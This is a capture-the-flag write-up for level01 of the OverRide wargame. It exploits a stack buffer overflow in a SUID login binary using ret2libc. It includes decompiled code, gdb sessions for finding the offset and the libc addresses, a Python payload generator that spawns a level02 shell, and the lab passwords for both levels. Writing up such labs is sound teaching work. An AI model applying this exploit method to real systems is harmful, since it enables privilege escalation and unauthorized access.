# Project Global instructions
## log with SSH on localhost or IP shown on network (routed to 4242 in QEMU)
```bash
ssh level01@127.0.0.1 -p 42420
```

> Once logged-in, you will have to find a way to read the ".pass" file with the "level0X" user account of the next level (X = number of next level).  
This ".pass" file is located at the home root of each (level00 exclu) user.

***********************************

## LOGIN
Login: level01  
password : uSq2ehEGT6c9S24zbshexZQBXUGrncxn5sD5QfGL

## Check the home directory and permissions
```bash
level01@OverRide:~$ ls -l
total 8
-rwsr-s---+ 1 level02 users 7360 Sep 10  2016 level01
```
> We have an executable file level01 with the SUID bit set, owned by level02.

## Try to run the executable
```bash
level01@OverRide:~$ ./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: test
verifying username....

nope, incorrect username...

level01@OverRide:~$ ./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password: test_password
nope, incorrect password...
```
The program asks for a username and then a password.

## Check the file type
```bash
level01@OverRide:~$ file level01
level01: setuid setgid ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=0x923fd646950abba3d31df70cad30a6a5ab5760e8, not stripped
```
it’s a 32-bit ELF executable

## Decompile the executable with Ghidra software or online Decompiler Explorer (https://dogbolt.org)
- Open the executable in Ghidra, we need to import locally the executable.  
The best view here is with angr in dogbolt.org.
```bash
scp -P 42420 level01@127.0.0.1:level01 .
level01 100% 7360     2.4MB/s   00:00
```
> Analyze the file in Ghidra (or review the provided source.c).  
> Check the decompiled code (or provided source)

## Key findings from the C code
Refer to level01/source.c for full code :

```c
// Global variable for username
char a_user_name[256]; // Or similar size based on fgets usage

int verify_user_name(void) {
  puts("verifying username....\n");
  return memcmp(a_user_name, "dat_wil", 7u); // Compares input username with "dat_wil"
}

int verify_user_pass(char *password_input) {
  return memcmp(password_input, "admin", 5u); // Compares input password with "admin"
}

int main(void) {
  char password_buffer[64]; // Buffer for password input, size 64
  // ...
  printf("Enter Username: ");
  fgets(a_user_name, 256, stdin); // Reads username into a_user_name
  // ... (remove newline from a_user_name) ...
  if (verify_user_name() != 0) {
    puts("nope, incorrect username...\n");
  } else {
    puts("Enter Password: ");
    fgets(password_buffer, 100, stdin); // Reads up to 99 chars into password_buffer (64 bytes) -> BUFFER OVERFLOW
    verify_user_pass(password_buffer);  // Checks password (expects "admin")
    puts("nope, incorrect password...\n"); // ALWAYS prints this, even if password is correct
  }
  return 1;
}
```
The verify_user_name function expects the username "dat_wil".  
The verify_user_pass function expects the password "admin".  

Crucially, fgets(password_buffer, 100, stdin) attempts to read up to 99 characters into password_buffer which is only 64 bytes large. This is a stack-based buffer overflow vulnerability.  

Even if both username and password are correct, the program prints "nope, incorrect password..." and exits.  
This means we must exploit the overflow, not just provide correct credentials.  

checksec output (shown when logging into level01) indicates "NX disabled", meaning the stack is executable.  
However, Ret2Libc is a more robust technique.  

## Exploit Plan: Stack Buffer Overflow + Ret2Libc
Provide "dat_wil" as the username.  
For the password, craft a payload to overflow password_buffer (64 bytes).  
Overwrite the saved EBP and the return address (EIP) on the stack.  
Make EIP point to the system() function in libc.  
Set up the stack so system() receives "/bin/sh" as its argument.  

## 1. Find the Offset to EIP
We need to determine how many bytes to send to overwrite EIP.

password_buffer size: 64 bytes.  
Saved EBP: 4 bytes.  
We'll use GDB with a pattern to find the exact offset.  

Create a 100Bytes pattern  
From : https://wiremask.eu/tools/buffer-overflow-pattern-generator/

``` pattern
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2A
```

```bash
level01@OverRide:~$ gdb -q ./level01
Reading symbols from /home/users/level01/level01...(no debugging symbols found)...done.
(gdb) r
Starting program: /home/users/level01/level01
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password:
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2A
nope, incorrect password...

Program received signal SIGSEGV, Segmentation fault.
0x37634136 in ?? ()
(gdb)
```
Get the Hex address of the EIP and paste it in the `Find the offset` part of previous website `Buffer overflow pattern generator`  
Register value : `0x37634136`  
Gives the offset of `80 Bytes`  

We have to remove 4 bytes for the saved EBP, so we have to send 76 bytes to reach the EIP.  
> This means we have 64 (buffer) + 12 (padding) + 4 (saved EBP) = 80 bytes to reach EIP  

## 2. Find Addresses (within GDB on the target machine)
We can add a breakpoint on the password ask at the array address:  
```c
fgets(&v0,100,stdin); // &v0 is at 0x0804856d
```

```bash
level01@OverRide:~$ gdb -q ./level01
Reading symbols from /home/users/level01/level01...(no debugging symbols found)...done.
(gdb) break *0x0804856d
Breakpoint 1 at 0x804856d
(gdb) r
Starting program: /home/users/level01/level01
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil # Provide the correct username
verifying username....
Enter Password: # It will stop here at the fgets call
Breakpoint 1, 0x0804856d in main ()
(gdb) p system
$1 = {<text variable, no debug info>} 0xf7e6aed0 <system>
(gdb) p exit
$2 = {<text variable, no debug info>} 0xf7e5eb70 <exit>
(gdb) info proc map # Find the memory range for /lib32/libc-X.XX.so
process 1671
Mapped address spaces:
	Start Addr   End Addr       Size     Offset objfile
	 0x8048000  0x8049000     0x1000        0x0 /home/users/level01/level01
	 0x8049000  0x804a000     0x1000        0x0 /home/users/level01/level01
	 0x804a000  0x804b000     0x1000     0x1000 /home/users/level01/level01
	0xf7e2b000 0xf7e2c000     0x1000        0x0
	0xf7e2c000 0xf7fcc000   0x1a0000        0x0 /lib32/libc-2.15.so # We can see the libc address range
	0xf7fcc000 0xf7fcd000     0x1000   0x1a0000 /lib32/libc-2.15.so
	0xf7fcd000 0xf7fcf000     0x2000   0x1a0000 /lib32/libc-2.15.so
	0xf7fcf000 0xf7fd0000     0x1000   0x1a2000 /lib32/libc-2.15.so
	0xf7fd0000 0xf7fd4000     0x4000        0x0
	0xf7fd8000 0xf7fdb000     0x3000        0x0
	0xf7fdb000 0xf7fdc000     0x1000        0x0 [vdso]
	0xf7fdc000 0xf7ffc000    0x20000        0x0 /lib32/ld-2.15.so
	0xf7ffc000 0xf7ffd000     0x1000    0x1f000 /lib32/ld-2.15.so
	0xf7ffd000 0xf7ffe000     0x1000    0x20000 /lib32/ld-2.15.so
	0xfffdd000 0xffffe000    0x21000        0x0 [stack]
(gdb) find 0xf7e2c000, 0xf7fcc000, "/bin/sh" # Find the address of "/bin/sh" in libc
0xf7f897ec
1 pattern found.
(gdb) x/s 0xf7f897ec # Verify the address
0xf7f897ec:	 "/bin/sh"
```

*Addresses :*
* system = 0xf7e6aed0
* exit = 0xf7e5eb70
* /bin/sh = 0xf7f897ec

## 3. Craft the Payload
The payload structure for Ret2Libc system("/bin/sh"):
> JUNK_BYTES (80) + system_addr_little_endian + exit_addr_little_endian + bin_sh_addr_little_endian

## Exploit
Python code to generate this:
``` python
python -c "
offset = 80
system_addr = b'\\xd0\\xae\\xe6\\xf7'
exit_addr = b'\\x70\\xeb\\xe5\\xf7'
bin_sh_addr = b'\\xec\\x97\\xf8\\xf7'
payload = b'dat_wil\\n'
payload += b'A' * offset
payload += system_addr
payload += exit_addr
payload += bin_sh_addr
with open('/tmp/exploit.py', 'wb') as f:
    f.write(payload)
"
```
It will generate the `tmp\exploit.py` to use in the next step.

# Get the flag
```bash
level01@OverRide:~$ (cat /tmp/exploit.py ; cat) | ./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: verifying username....

Enter Password:
admin
nope, incorrect password...

whoami
level02
cd ../level02
pwd
/home/users/level02
cat .pass
PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv
```

# Access level02
```bash
level01@OverRide:~$ su level02
Password: PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
No RELRO        No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   /home/users/level02/level02
```
